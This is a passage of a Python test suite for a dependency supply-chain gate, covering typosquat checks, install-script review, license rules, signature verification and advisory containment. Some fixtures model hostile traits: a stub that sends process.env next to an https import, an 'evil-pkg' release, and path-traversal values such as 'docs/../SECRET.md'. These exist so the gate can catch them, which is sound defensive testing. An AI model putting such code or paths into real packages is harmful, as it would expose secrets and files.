            "scan neutered": lambda p: p["supply_chain"]["capability_scan"].update(max_package_bytes=0),
        }
        for label, weaken in weakenings.items():
            with self.subTest(weakening=label):
                policy = copy.deepcopy(self.policy)
                weaken(policy)
                self.assertTrue(ds.policy_errors(policy), label)
                self.write_repository()
                (self.root / ds.POLICY_PATH).write_text(json.dumps(policy))
                with self.assertRaises(ds.EvidenceError):
                    ds.load_policy(self.root)

    def test_l_invalid_evidence_never_certifies(self):
        self.offline.add("tiny-helper")
        with self.assertRaises(ds.EvidenceError):
            self.run_gate()
        self.offline.clear()
        with self.assertRaises(ds.EvidenceError), patch.object(ds.shutil, "which", return_value=None):
            ds.verify_signatures([{"message": "x", "signatures": []}], self.policy["registry_signatures"]["keys"])
        with patch.object(ds.subprocess, "run", return_value=subprocess.CompletedProcess([], 0, stdout="not json")), self.assertRaises(ds.EvidenceError):
            ds.run_audit(self.root, pnpm="pnpm")
        self.audit = {"advisories": {"1": {"module_name": "left-pad", "severity": "weird", "findings": []}}}
        with self.assertRaises(ds.EvidenceError):
            self.run_gate()

    def test_real_npm_registry_signature_verifies_against_the_pinned_key(self):
        keys = json.loads((ROOT / ds.POLICY_PATH).read_text())["registry_signatures"]["keys"]
        integrity = "sha512-iny/40PEGkNJQ5/Pv6z3nm6FbRAby32GeZRjCUJk2WnNDbgPSTcdI+DDvLqsgBdD4cD5sMtMheqPPnehCCa8Nw=="
        signature = {"keyid": "SHA256:DhQ8wR5APBvFHLF/+Tc+AYvPOdTpcIDqOhxsBHRwC7U",
                     "sig": "MEUCIBnLUUnTzxl2Z+M3s8fSGAPcNUolW17SS0KQMV5sJmDSAiEAj4Q5XCHZMOV0YlMjd6iKTAKgWW2Z8HlpPBoOgJ4AKPQ="}
        legacy = {"keyid": "SHA256:jl3bwswu80PjjokCgh0o2w5c2U4LhQAE57gj9cz1kzA",
                  "sig": "MEQCIHtPpKlaDF3QN9vNEImDylgjhVgE1cPX5dxgADkO3cbOAiBDRht6eiKjXoYA0jCizl4yJnAJLrUoRkZtth0Uw0e5aQ=="}
        verdicts = ds.verify_signatures([
            {"message": f"minimatch@11.0.3:{integrity}", "signatures": [signature]},
            {"message": f"minimatch@11.0.4:{integrity}", "signatures": [signature]},
            {"message": "wrappy@1.0.2:sha512-l4Sp/DRseor9wL6EvV2+TuQn63dMkPjZ/sp9XkghTEbV9KlPS1xUsZ3u7/IQO4wxtcFB4bgpQPRcR3QCvezPcQ==", "signatures": [legacy]},
        ], keys)
        self.assertEqual(verdicts, [["valid"], ["invalid"], ["valid"]])

    def test_expired_key_cannot_sign_a_later_release(self):
        self.policy["registry_signatures"]["keys"][-1]["expires"] = "2020-06-01T00:00:00.000Z"
        self.assertIn(("left-pad@1.3.0", "registry-signature-invalid", ds.BLOCK), self.findings(self.run_gate()))


MIT_TEXT = ("MIT License\n\nPermission is hereby granted, free of charge, to any person obtaining a copy of this software ...\n\n"
            "THE SOFTWARE IS PROVIDED \"AS IS\", WITHOUT WARRANTY OF ANY KIND, EXPRESS OR IMPLIED.\n")


class ReviewHardening(Harness):
    """Regression tests for the adversarial review of BUILD-FLOFI-CI-ARCHITECTURE-001 (round one)."""

    def install(self, identity, files):
        name, version = ds.split_identity(identity)
        directory = self.root / "node_modules/.pnpm" / (name.replace("/", "+") + "@" + version) / "node_modules" / name
        directory.mkdir(parents=True, exist_ok=True)
        (directory / "package.json").write_text(json.dumps({"name": name, "version": version}))
        for relative, text in files.items():
            (directory / relative).write_text(text)

    def test_lockfile_edges_must_match_the_published_manifests(self):
        self.assert_pass(self.run_gate())
        cases = {
            "undeclared edge": lambda: self.package("tool-kit@2.0.0").update(declared={}),
            "aliased edge": lambda: self.package("tool-kit@2.0.0")["deps"].update({"tiny-helper": "left-pad@1.3.0"}),
            "version outside range": lambda: self.package("tool-kit@2.0.0").update(declared={"tiny-helper": "^2.0.0"}),
            "override ignored": lambda: setattr(self, "workspace", self.workspace + "overrides:\n  'tool-kit@2.0.0>tiny-helper': 1.0.0\n"),
            "removed by override": lambda: setattr(self, "workspace", self.workspace + "overrides:\n  'tool-kit@2.0.0>tiny-helper': '-'\n"),
            "direct specifier mismatch": lambda: self.world["specifiers"].update({("packages/a", "left-pad"): "1.2.0"}),
        }
        for label, mutate in cases.items():
            with self.subTest(case=label):
                self.setUp()
                mutate()
                evidence = self.run_gate()
                self.assertEqual(evidence["decision"], ds.BLOCK, label)
                self.assertIn("graph-substitution", {code for _, code, _ in self.findings(evidence)}, label)
        # An override that the lockfile honours, and a declared npm: alias, are accepted.
        self.setUp()
        self.workspace += "overrides:\n  'tool-kit@2.0.0>tiny-helper': 1.1.0\n"
        self.package("tool-kit@2.0.0")["declared"] = {"tiny-helper": "^1.0.0", "pad": "npm:left-pad@^1.3.0"}
        self.package("tool-kit@2.0.0")["deps"]["pad"] = "left-pad@1.3.0"
        self.assert_pass(self.run_gate())

    def test_peer_rules_and_meta_only_peers_are_honoured(self):
        self.package("tool-kit@2.0.0").update(declared={})
        self.package("tool-kit@2.0.0")["deps"] = {"tiny-helper": "1.1.0"}
        self.package("tool-kit@2.0.0")["peer_meta"] = True
        evidence = self.run_gate()
        self.assert_pass(evidence)  # a peer named only in peerDependenciesMeta is an optional `*` peer (sharp's @types/node)

    def test_stray_lockfiles_block(self):
        self.write_repository()
        (self.root / "pnpm-lock.feature.yaml").write_text("lockfileVersion: '9.0'\n")
        self.assertIn(("<configuration>", "policy-bypass", ds.BLOCK), self.findings(self.run_gate()))

    def test_typo_of_a_direct_dependency_is_checked_even_when_it_is_direct(self):
        self.world["importers"]["packages/a"]["dependencies"]["tool-kitt"] = "1.0.0"
        self.add("tool-kitt@1.0.0", history=0, created=iso(NOW - datetime.timedelta(days=2)))
        self.assertIn(("tool-kitt@1.0.0", "typosquat-suspect", ds.REVIEW), self.findings(self.run_gate()))

    def test_undeclared_license_is_read_from_the_archive(self):
        identity = self.add("no-license-meta@1.0.0", parent="tool-kit@2.0.0", license=None)
        self.write_repository()
        self.assertIn((identity, "license-missing", ds.REVIEW), self.findings(self.run_gate()))
        self.install(identity, {"LICENSE": MIT_TEXT})
        evidence = self.run_gate()
        self.assert_pass(evidence)
        record = next(r for r in evidence["packages"] if r["identity"] == identity)
        self.assertEqual((record["license"]["declared"], record["license"]["archive"]), (None, "MIT"))
        self.install(identity, {"LICENSE": MIT_TEXT, "COPYING": "Proprietary. All rights reserved.\n"})
        self.assertIn((identity, "license-missing", ds.REVIEW), self.findings(self.run_gate()))

    def test_esprima_requires_exact_license_bytes_and_archive(self):
        reviewed = self.policy["licenses"]["esprima_bsd"]
        identity = self.add("esprima@1.2.5", parent="tool-kit@2.0.0", license=None, integrity=reviewed["integrity"])
        path = Path("third_party/licenses/esprima-1.2.5-LICENSE.BSD")
        notice = (ROOT / path).read_text()
        (self.root / path).parent.mkdir(parents=True)
        (self.root / path).write_text(notice)
        self.install(identity, {"LICENSE.BSD": notice})
        evidence = self.run_gate()
        self.assert_pass(evidence)
        record = next(r for r in evidence["packages"] if r["identity"] == identity)
        self.assertEqual((record["license"]["declared"], record["license"]["archive"]), (None, "BSD-2-Clause"))
        for label in ("changed notice", "changed archive license", "different release bytes", "conflicting terms"):
            with self.subTest(label=label):
                (self.root / path).write_text(notice + ("!" if label == "changed notice" else ""))
                self.install(identity, {"LICENSE.BSD": notice + ("!" if label == "changed archive license" else "")})
                self.package(identity)["integrity"] = integrity_of("changed") if label == "different release bytes" else reviewed["integrity"]
                if label == "conflicting terms":
                    self.install(identity, {"COPYING": "Noncommercial"})
                self.assertIn((identity, "license-missing", ds.REVIEW), self.findings(self.run_gate()))

    def test_first_stable_release_compares_with_its_prereleases(self):
        hook = {"install": "node-gyp rebuild"}
        self.add("native-thing@1.0.0", parent="tool-kit@2.0.0", history=0, scripts=hook, prior={"version": "1.0.0-rc.1", "scripts": hook})
        self.assert_pass(self.run_gate())

    def test_developer_sdk_has_no_dependencies_at_all(self):
        self.world["importers"]["packages/developer-sdk"] = {"dependencies": {"@defi-workflow-engine/a": "link:../a"}}
        self.world["specifiers"][("packages/developer-sdk", "@defi-workflow-engine/a")] = "workspace:0.1.0"
        self.assertIn(("<configuration>", "workspace-constraint", ds.BLOCK), self.findings(self.run_gate()))

    def test_alias_is_resolvable_by_one_identity_exception(self):
        del self.world["importers"]["packages/a"]["dependencies"]["left-pad"]
        self.world["importers"]["packages/a"]["dependencies"]["pad"] = "left-pad@1.3.0"
        self.world["specifiers"][("packages/a", "pad")] = "npm:left-pad@1.3.0"
        evidence = self.run_gate()
        self.assertIn(("left-pad@1.3.0", "alias-substitution", ds.REVIEW), self.findings(evidence))
        integrity = next(r for r in evidence["packages"] if r["identity"] == "left-pad@1.3.0")["integrity"]
        self.policy["exceptions"].append({"id": "pad-alias", "resolves": ["alias-substitution"], "identity": "left-pad@1.3.0",
                                          "integrity": integrity, "reason": "Fixture: a reviewed npm alias kept for an API name.",
                                          "approved_by": "Owner", "approved_at": "2026-11-02", "record": "docs/builds/X.md"})
        self.assert_pass(self.run_gate())

    def test_change_classes_compare_within_the_major_line(self):
        self.add("multi@7.29.9", parent="tool-kit@2.0.0")
        self.package("left-pad@1.3.0")["deps"] = {"multi": "8.0.8"}
        self.add("multi@8.0.8")
        self.package("tool-kit@2.0.0")["declared"] = {"tiny-helper": "^1.1.0", "multi": "^7.0.0"}
        before = copy.deepcopy(self.world)
        del self.world["packages"]["multi@7.29.9"]
        self.add("multi@7.29.10")
        self.package("tool-kit@2.0.0")["deps"]["multi"] = "7.29.10"
        evidence = self.run_gate(base_world_value=before)
        changes = {r["identity"]: r["change"] for r in evidence["packages"]}
        self.assertEqual((changes["multi@7.29.10"], changes["multi@8.0.8"]), ("upgraded", "unchanged"))
        self.assertEqual(evidence["summary"]["changes"].get("replaced (prior version left the graph)"), 1)

    def test_non_spdx_prohibited_families_block(self):
        licenses = self.policy["licenses"]
        for text in ("GPL", "GPLv3", "AGPLv3", "GNU GPL", "gpl-2.0+", "SSPL", "MIT AND GPL v3"):
            with self.subTest(license=text):
                self.assertEqual(ds.evaluate_license(text, licenses)[0], "prohibited")
        for text, category in (("LGPLv3", "review"), ("GPL-2.0-only WITH Classpath-exception-2.0", "review"), ("MIT OR GPLv2", "allowed")):
            self.assertEqual(ds.evaluate_license(text, licenses)[0], category, text)

    def test_identity_exception_is_bound_to_the_reviewed_archive(self):
        identity = self.add("hooked@1.0.0", parent="tool-kit@2.0.0", scripts={"postinstall": "node setup.js"})
        evidence = self.run_gate()
        self.assertIn((identity, "install-script-introduced", ds.REVIEW), self.findings(evidence))
        integrity = next(r for r in evidence["packages"] if r["identity"] == identity)["integrity"]
        entry = {"id": "hooked-setup", "resolves": ["install-script-introduced"], "identity": identity, "integrity": integrity,
                 "reason": "Fixture: the postinstall hook was read and only copies a bundled file.", "approved_by": "Owner",
                 "approved_at": "2026-11-02", "record": "docs/builds/X.md"}
        self.policy["exceptions"].append(entry)
        self.assert_pass(self.run_gate())
        # Different bytes under the same name@version (or a later version) need their own review.
        self.package(identity)["integrity"] = integrity_of("other archive")
        evidence = self.run_gate()
        finding = next(f for r in evidence["packages"] if r["identity"] == identity for f in r["findings"] if f["code"] == "install-script-introduced")
        self.assertNotIn("resolved_by", finding)
        self.assertIn("integrity differs", " ".join(finding["exception_mismatch"]))

    def test_cli_exit_codes(self):
        for decision, code in ((ds.PASS, 0), (ds.REVIEW, 2), (ds.BLOCK, 3)):
            with self.subTest(decision=decision), patch.object(ds, "verify", return_value={"decision": decision}):
                self.assertEqual(ds.main(["verify"]), code)
        with patch.object(ds, "verify", side_effect=ds.EvidenceError("registry unavailable")), patch("sys.stderr", io.StringIO()) as err:
            self.assertEqual(ds.main(["verify"]), 1)
        self.assertIn("INVALID", err.getvalue())

    def test_evaluation_time_never_changes_a_decision(self):
        """Publication age relative to *now* is never a gate: the same graph (with a REVIEW and a BLOCK in it) decides
        identically one minute or three years after publication. Typosquat 'established' uses the package's own history
        (first publication to this release), which does not move with time."""
        self.add("lefft-pad@1.0.0", parent="tool-kit@2.0.0", history=0, created="2021-01-01T00:00:00.000Z",
                 published="2021-01-01T00:01:00.000Z")
        self.add("evil-pkg@0.0.1-security", parent="tool-kit@2.0.0")
        results = []
        for now in (datetime.datetime(2021, 1, 1, 0, 2, tzinfo=datetime.timezone.utc), NOW, NOW + datetime.timedelta(days=1100)):
            with patch.object(ds.datetime, "datetime", wraps=datetime.datetime):
                self.write_repository()
                documents = self.registry()
                with patch.object(ds, "run_audit", return_value=self.audit), patch.object(ds, "baseline", return_value=(None, False)), \
                        redirect_stdout(io.StringIO()):
                    evidence = ds.verify(self.root, self.temp / ds.EVIDENCE_NAME, base_ref=None, fetch=self.fetch_from(documents), now=now)
            results.append(sorted((r["identity"], r["decision"]) for r in evidence["packages"]))
        self.assertEqual(results[0], results[1])
        self.assertEqual(results[1], results[2])
        self.assertIn(("lefft-pad@1.0.0", ds.REVIEW), results[0])
        self.assertIn(("evil-pkg@0.0.1-security", ds.BLOCK), results[0])

    def test_move_to_trusted_publishing_is_not_a_risk_trigger(self):
        """A framework that bundles `debug` (Object.keys(process.env)) or serializes its env next to network code and
        switches to attested, trusted publishing must not need a review; the same switch without provenance does."""
        repo = {"type": "git", "url": "git+https://github.com/example/framework.git"}
        cases = (({"publisher": "GitHub Actions", "attested": True, "trusted": True, "repository": repo}, ds.PASS),
                 ({"publisher": "GitHub Actions", "attested": True, "repository": repo}, ds.PASS),  # same repository
                 ({"publisher": "someone-else", "repository": repo}, ds.REVIEW))
        for details, decision in cases:
            with self.subTest(details=details):
                self.setUp()
                identity = self.add("framework@2.0.0", parent="tool-kit@2.0.0",
                                    prior={"version": "1.9.0", "publisher": "release-bot", "repository": repo}, **details)
                self.write_repository()
                self.install(identity, {"index.js": "const https = require('https');\nconst env = JSON.stringify(process.env);\n"})
                record = next(r for r in self.run_gate()["packages"] if r["identity"] == identity)
                self.assertEqual(record["decision"], decision, record["findings"])
                self.assertIn("publisher-changed", record["signals"])  # always recorded as evidence
        self.setUp()
        identity = self.add("debug-like@2.0.0", parent="tool-kit@2.0.0", publisher="someone-else")
        self.write_repository()
        self.install(identity, {"index.js": "const https = require('https');\nObject.keys(process.env).filter(k => /^debug_/i.test(k));\n"})
        self.assertEqual(next(r for r in self.run_gate()["packages"] if r["identity"] == identity)["decision"], ds.PASS)

    def test_dist_tag_dependencies_are_accepted_for_the_same_package(self):
        self.package("tool-kit@2.0.0")["declared"] = {"tiny-helper": "latest", "pad": "npm:left-pad@latest"}
        self.package("tool-kit@2.0.0")["deps"]["pad"] = "left-pad@1.3.0"
        self.assert_pass(self.run_gate())
        self.package("tool-kit@2.0.0")["deps"]["tiny-helper"] = "left-pad@1.3.0"  # a tag never licenses another package
        self.assertIn("graph-substitution", {code for _, code, _ in self.findings(self.run_gate())})

    def test_merged_branch_lockfiles_block(self):
        for setting in ("mergeGitBranchLockfiles: true\n", "mergeGitBranchLockfilesBranchPattern:\n  - main\n"):
            with self.subTest(setting=setting.split(":")[0]):
                self.setUp()
                self.workspace += setting
                self.assertIn(("<configuration>", "policy-bypass", ds.BLOCK), self.findings(self.run_gate()))

    def test_license_exception_without_parents_follows_new_dependents(self):
        """A data/tooling license exception (caniuse-lite, lightningcss) is about the license, not who depends on it:
        a routine new dependent passes. Exceptions that keep `parents` (sharp's LGPL binaries) still return to review."""
        self.add("cc-data@1.0.0", parent="tool-kit@2.0.0", license="CC-BY-4.0")
        self.policy["exceptions"].append({"id": "cc-data", "resolves": ["license-review"], "packages": ["cc-data"], "license": "CC-BY-4.0",
                                          "reason": "Fixture: attribution data used unmodified by any dependent.",
                                          "approved_by": "Owner", "approved_at": "2026-11-02", "record": "docs/builds/X.md"})
        self.assert_pass(self.run_gate())
        self.package("left-pad@1.3.0")["deps"] = {"cc-data": "1.0.0"}
        self.assert_pass(self.run_gate())

    def test_semver_matches_node_semver(self):
        cases = [("1.2.3", "^1.2.0", True), ("2.0.0", "^1.2.0", False), ("0.2.5", "^0.2.3", True), ("0.3.0", "^0.2.3", False),
                 ("0.0.4", "^0.0.3", False), ("1.2.9", "~1.2.3", True), ("1.3.0", "~1.2.3", False), ("2.0.0", "1.x", False),
                 ("2.3.4", "1.2.3 - 2.3.4", True), ("2.4.0", "1.2.3 - 2.3", False), ("3.1.0", ">=1.0.0 <2.0.0 || ^3", True),
                 ("1.2.3-beta.1", "^1.2.3-beta.0", True), ("1.2.4-beta.1", "^1.2.3-beta.0", False), ("1.2.3-beta", "^1.2.0", False),
                 ("2.0.0-0", "^1.0.0", False), ("0.5.9", "> 0.5", False), ("1.3.0", "<=1.2", False), ("0.1.0", "^0.0.x", False),
                 ("5.0.0", "*", True), ("1.0.0", "", True), ("2.0.0", "<*", False)]
        self.assertEqual([c for c in cases if ds.satisfies(c[0], c[1]) != c[2]], [])


class AdvisoryContainment(Harness):
    """DEC-0058: a development/CI-only advisory with no compatible fix is CONTAINED by one exact record, re-proved every run."""

    GHSA = "GHSA-9f9f-9f9f-9f9f"
    RELEASE = "glob-lib@1.0.4"

    def setUp(self):
        super().setUp()
        self.add(self.RELEASE, parent="tool-kit@2.0.0")  # tool-kit is a root devDependency: development/CI only
        self.advise()
        self.record = {"advisory": self.GHSA, "identity": self.RELEASE, "integrity": integrity_of("archive:" + self.RELEASE),
                       "dependents": ["tool-kit"], "record": "docs/security/ADVISORY-test.md",
                       "exposure": "Fixture: glob patterns come from committed configuration only."}
        self.policy["contained_advisories"] = [self.record]

    def advise(self, severity="high", identity=None, patched=">=1.0.5", vulnerable="<=1.0.4", ghsa=None):
        name, version = ds.split_identity(identity or self.RELEASE)
        self.audit = {"advisories": {"9": {"id": 9, "module_name": name, "severity": severity, "github_advisory_id": ghsa or self.GHSA,
                                           "title": "ReDoS", "vulnerable_versions": vulnerable, "patched_versions": patched,
                                           "findings": [{"version": version, "paths": [".>tool-kit>" + name]}]}}}

    # Production code of the fixture: a backend entry point that imports only the production dependency. Tests replace or
    # add files here; they are written after every repository rewrite.
    ENTRY = {"apps/web/backend/main.ts": "import { serve } from './server.ts';\nimport type { Tool } from 'tool-kit';\nserve();\n",
             "apps/web/backend/server.ts": "import { pad } from 'left-pad';\nexport const serve = () => pad('x', 2);\n"}

    def write_repository(self):
        super().write_repository()
        shutil.rmtree(self.root / "apps", ignore_errors=True)
        (self.root / "docs/security").mkdir(parents=True, exist_ok=True)
        (self.root / "docs/security/ADVISORY-test.md").write_text("# Fixture assessment\n")
        for path, text in {**self.ENTRY, **self.sources}.items():
            if text is not None:
                (self.root / path).parent.mkdir(parents=True, exist_ok=True)
                (self.root / path).write_text(text)

    @property
    def sources(self):
        return self.__dict__.setdefault("_sources", {})

    def vulnerability(self, evidence, identity=None):
        record = next(r for r in evidence["packages"] if r["identity"] == (identity or self.RELEASE))
        return record, next(f for f in record["findings"] if f["code"] == "vulnerability")

    def assert_blocked(self, why, identity=None):
        evidence = self.run_gate()
        self.assertEqual(evidence["decision"], ds.BLOCK)
        record, finding = self.vulnerability(evidence, identity)
        self.assertEqual((record["decision"], finding["decision"]), (ds.BLOCK, ds.BLOCK))
        self.assertTrue(any(why in reason for reason in finding["containment_refused"]), finding)
        return evidence, finding

    def test_contained_without_expiry_and_accepted_by_the_sbom_gate(self):
        evidence = self.run_gate()
        self.assertEqual(evidence["decision"], ds.CONTAINED)
        self.assertEqual(ds.EXIT[evidence["decision"]], 0)
        record, finding = self.vulnerability(evidence)
        self.assertEqual((record["decision"], record["exposure"], finding["decision"]), (ds.CONTAINED, "development", ds.CONTAINED))
        self.assertEqual(finding["contained_by"], {"advisory": self.GHSA, "record": "docs/security/ADVISORY-test.md"})
        self.assertEqual(evidence["summary"]["contained"], [{"advisory": self.GHSA, "identity": self.RELEASE, "severity": "high",
                                                              "record": "docs/security/ADVISORY-test.md"}])
        self.assertEqual(evidence["summary"]["decisions"][ds.CONTAINED], 1)
        self.assertIn(f"CONTAINED {self.RELEASE}: vulnerability: {self.GHSA}", self.output)
        self.assertEqual(self.validate_sbom()[0], 0)
        # Same evidence a year later: still contained, nothing to renew.
        with patch.object(ds, "run_audit", return_value=self.audit):
            self.write_repository()
            documents = self.registry()
            with patch.object(ds, "baseline", return_value=(None, False)), redirect_stdout(io.StringIO()):
                again = ds.verify(self.root, self.temp / ds.EVIDENCE_NAME, base_ref=None, fetch=self.fetch_from(documents),
                                  now=NOW + datetime.timedelta(days=400))
        self.assertEqual(again["decision"], ds.CONTAINED)

    def test_new_advisory_blocks_and_prints_the_one_record_to_add(self):
        self.policy["contained_advisories"] = []
        _, finding = self.assert_blocked(ds.CONTAINMENT_MISSING)
        self.assertEqual(finding["containment_refused"], [ds.CONTAINMENT_MISSING])
        suggested = finding["containment_record"]
        self.assertEqual({k: suggested[k] for k in ("advisory", "identity", "integrity", "dependents")},
                         {k: self.record[k] for k in ("advisory", "identity", "integrity", "dependents")})
        self.assertIn("contain it with this record", self.output)
        # Another advisory on the same release is a new risk: the record names one advisory only.
        self.policy["contained_advisories"] = [self.record]
        self.advise(ghsa="GHSA-2222-3333-4444")
        self.assert_blocked(ds.CONTAINMENT_MISSING)

    def test_production_reachability_blocks(self):
        self.package("left-pad@1.3.0")["deps"] = {"glob-lib": "1.0.4"}
        self.record["dependents"] = ["left-pad", "tool-kit"]
        _, finding = self.assert_blocked("reachable from production dependencies: <importer:packages/a> > left-pad@1.3.0 > glob-lib@1.0.4")
        self.assertNotIn("containment_record", finding)
        # A production dependency itself is never contained either.
        self.policy["contained_advisories"] = [{**self.record, "identity": "left-pad@1.3.0",
                                                "integrity": integrity_of("archive:left-pad@1.3.0"), "dependents": ["<importer:packages/a>"]}]
        self.advise(identity="left-pad@1.3.0")
        self.assert_blocked("reachable from production dependencies", identity="left-pad@1.3.0")

    def test_critical_advisories_are_never_contained(self):
        self.advise(severity="critical")
        _, finding = self.assert_blocked("critical advisories are never contained")
        self.assertNotIn("containment_record", finding)

    def test_another_archive_or_a_new_dependent_blocks(self):
        self.record["integrity"] = integrity_of("a different archive")
        self.assert_blocked("the locked archive (integrity) is not the one assessed")
        self.record["integrity"] = integrity_of("archive:" + self.RELEASE)
        self.add("bundler@3.0.0", parent="tool-kit@2.0.0", deps={"glob-lib": "1.0.4"})
        self.assert_blocked("new dependents not covered by the assessment: bundler")
        # A dependent that disappears narrows the exposure: still contained.
        self.record["dependents"] = ["bundler", "tool-kit", "old-tool"]
        self.assertEqual(self.run_gate()["decision"], ds.CONTAINED)

    def test_a_compatible_official_fix_must_be_taken(self):
        self.package(self.RELEASE)["extra_releases"] = {"1.0.5": {}}
        self.assert_blocked("a compatible official fix exists (tool-kit@2.0.0 accepts 1.0.5): update")

    def test_incompatible_deprecated_prerelease_or_still_vulnerable_releases_are_not_fixes(self):
        self.package(self.RELEASE)["extra_releases"] = {"2.0.0": {}, "1.0.6": {"deprecated": "broken release"},
                                                        "1.0.7-beta.1": {}, "1.0.3": {}}
        self.advise(vulnerable="<=1.0.4 || >=2.0.0 <2.0.1", patched=">=1.0.5 <2.0.0 || >=2.0.1")
        self.assertEqual(self.run_gate()["decision"], ds.CONTAINED)
        self.advise(patched="<0.0.0", vulnerable="*")  # npm's "no fix exists"
        self.assertEqual(self.run_gate()["decision"], ds.CONTAINED)
        self.advise(patched=None, vulnerable=None)
        self.assert_blocked("needed to prove there is no compatible fix are unavailable")

    def test_direct_development_dependency_follows_its_compatible_line(self):
        self.world["importers"]["."]["devDependencies"]["glob-lib"] = "1.0.4"
        self.record["dependents"] = ["<importer:.>", "tool-kit"]
        self.package(self.RELEASE)["extra_releases"] = {"2.0.0": {}}
        self.advise(patched=">=2.0.0", vulnerable="<2.0.0")
        self.assertEqual(self.run_gate()["decision"], ds.CONTAINED)
        self.package(self.RELEASE)["extra_releases"] = {"1.9.0": {}, "2.0.0": {}}
        self.advise(patched=">=1.9.0", vulnerable="<1.9.0")
        self.assert_blocked("<importer:.> accepts 1.9.0")

    def test_optional_peer_metadata_does_not_widen_a_declared_peer_range(self):
        # fdir's shape: peerDependencies {picomatch: ^3 || ^4} plus peerDependenciesMeta {picomatch: optional}.
        self.package("tool-kit@2.0.0")["declared"] = {"tiny-helper": "^1.1.0"}
        self.package("tool-kit@2.0.0")["peer_ranges"] = {"glob-lib": "^1.0.0"}
        self.package(self.RELEASE)["extra_releases"] = {"2.0.0": {}}
        self.advise(patched=">=2.0.0", vulnerable="<2.0.0")
        self.assertEqual(self.run_gate()["decision"], ds.CONTAINED)

    def test_dist_tag_admits_only_its_current_target(self):
        self.package("tool-kit@2.0.0")["declared"] = {"tiny-helper": "^1.1.0", "glob-lib": "latest"}
        self.package(self.RELEASE)["extra_releases"] = {"1.0.5": {}}
        self.package(self.RELEASE)["dist_tags"] = {"latest": "1.0.4"}
        self.assertEqual(self.run_gate()["decision"], ds.CONTAINED)
        self.package(self.RELEASE)["dist_tags"] = {"latest": "1.0.5"}
        self.assert_blocked("tool-kit@2.0.0 accepts 1.0.5")

    def test_a_dependent_update_that_takes_the_fix_or_drops_the_package_must_be_taken(self):
        self.package("tool-kit@2.0.0")["declared"] = {"tiny-helper": "^1.1.0", "glob-lib": "1.0.4"}  # exact pin
        self.package(self.RELEASE)["extra_releases"] = {"1.0.5": {}}
        self.package("tool-kit@2.0.0")["extra_releases"] = {"3.0.0": {"dependencies": {"glob-lib": "^1.0.5"}}}
        self.assertEqual(self.run_gate()["decision"], ds.CONTAINED)  # 3.0.0 is outside the root's ^2.0.0 line
        self.package("tool-kit@2.0.0")["extra_releases"]["2.0.1"] = {"dependencies": {"glob-lib": "1.0.5"}}
        self.assert_blocked("tool-kit@2.0.0 updates to tool-kit@2.0.1, which accepts 1.0.5")
        self.package("tool-kit@2.0.0")["extra_releases"] = {"2.1.0": {"dependencies": {"tiny-helper": "^1.1.0"}}}
        self.package(self.RELEASE)["extra_releases"] = {}
        self.assert_blocked("tool-kit@2.0.0 updates to tool-kit@2.1.0, which no longer depends on glob-lib")

    def test_production_code_that_imports_the_development_tool_blocks(self):
        for label, files in {
            "static import": {"apps/web/backend/server.ts": "import { make } from 'tool-kit';\nexport const serve = make;\n"},
            "dynamic import": {"apps/web/backend/server.ts": "export const serve = () => import('tool-kit/sub');\n"},
            "require": {"apps/web/backend/server.ts": "const kit = require('tool-kit');\nexport const serve = kit;\n"},
            "re-export": {"apps/web/backend/server.ts": "export { make as serve } from 'tool-kit';\n"},
            "through a workspace package": {"apps/web/backend/server.ts": "export { serve } from '@defi-workflow-engine/a';\n",
                                            "packages/a/src/index.ts": "export * from './serve.js';\n",
                                            "packages/a/src/serve.ts": "import { make } from 'tool-kit';\nexport const serve = make;\n"},
            "app route": {"apps/web/src/app/api/route.ts": "import { make } from 'tool-kit';\nexport const GET = make;\n"},
        }.items():
            with self.subTest(label):
                self.sources.clear()
                self.sources.update(files)
                _, finding = self.assert_blocked("production code imports tool-kit@2.0.0")
                self.assertNotIn("containment_record", finding)

    def test_test_only_helpers_and_type_imports_do_not_count(self):
        self.sources.update({
            "apps/web/src/test-utils/session.ts": "import { vi } from 'tool-kit';\nexport const fake = vi;\n",
            "apps/web/backend/server.test.ts": "import { make } from 'tool-kit';\n",
            "apps/web/backend/server.ts": "import type { Make } from 'tool-kit';\nexport type { Kit } from 'tool-kit';\n"
                                          "import { pad } from 'left-pad';\nexport const serve = () => pad('x', 2);\n"})
        evidence = self.run_gate()
        self.assertEqual(evidence["decision"], ds.CONTAINED)
        self.assertEqual(evidence["summary"]["production_import_walk"], {"entries": 1, "modules": 2})

    def test_no_production_entry_point_cannot_prove_containment(self):
        self.sources.update({path: None for path in self.ENTRY})
        self.ENTRY = {}
        self.assert_blocked("no production entry point")

    def test_the_whole_graph_audit_command_is_pinned(self):
        calls = []

        def run(arguments, **_):
            calls.append(arguments)
            return subprocess.CompletedProcess(arguments, 0, stdout=json.dumps({"advisories": {}}), stderr="")
        with patch.object(ds.subprocess, "run", run):
            ds.run_audit(self.root, pnpm="pnpm")
        self.assertEqual(calls, [["pnpm", "audit", "--json", "--registry", "https://registry.npmjs.org/"]])

    def test_missing_assessment_document_blocks(self):
        self.record["record"] = "docs/security/ADVISORY-missing.md"
        self.assert_blocked("assessment document docs/security/ADVISORY-missing.md is missing")

    def test_unused_record_is_reported_never_blocking(self):
        self.audit = {"advisories": {}}
        evidence = self.run_gate()
        self.assert_pass(evidence)
        self.assertEqual(evidence["summary"]["containment_records_unused"], [f"{self.GHSA} {self.RELEASE}"])

    def test_records_are_exact_and_cannot_widen(self):
        good = copy.deepcopy(self.policy)
        self.assertEqual(ds.policy_errors(good), [])
        mutations = {
            "expiry field": lambda r: r.update(expires="2027-01-01"),
            "approval field": lambda r: r.update(approved_by="Owner"),
            "missing exposure": lambda r: r.pop("exposure"),
            "range identity": lambda r: r.update(identity="glob-lib@^1.0.0"),
            "name only": lambda r: r.update(identity="glob-lib"),
            "not sha512": lambda r: r.update(integrity="sha1-AAAAAAAAAAAAAAAAAAAAAAAAAAA="),
            "no dependents": lambda r: r.update(dependents=[]),
            "glob dependent": lambda r: r.update(dependents=["tool-*"]),
            "duplicate dependent": lambda r: r.update(dependents=["tool-kit", "tool-kit"]),
            "not a GHSA": lambda r: r.update(advisory="CVE-2026-112366"),
            "short exposure": lambda r: r.update(exposure="dev only"),
            "record outside docs": lambda r: r.update(record="/etc/passwd.md"),
            "record escapes docs": lambda r: r.update(record="docs/../SECRET.md"),
        }
        for label, mutate in mutations.items():
            with self.subTest(label):
                bad = copy.deepcopy(good)
                mutate(bad["contained_advisories"][0])
                self.assertTrue(ds.policy_errors(bad), label)
        duplicate = copy.deepcopy(good)
        duplicate["contained_advisories"].append(copy.deepcopy(self.record))
        self.assertTrue(any("duplicate record" in e for e in ds.policy_errors(duplicate)))
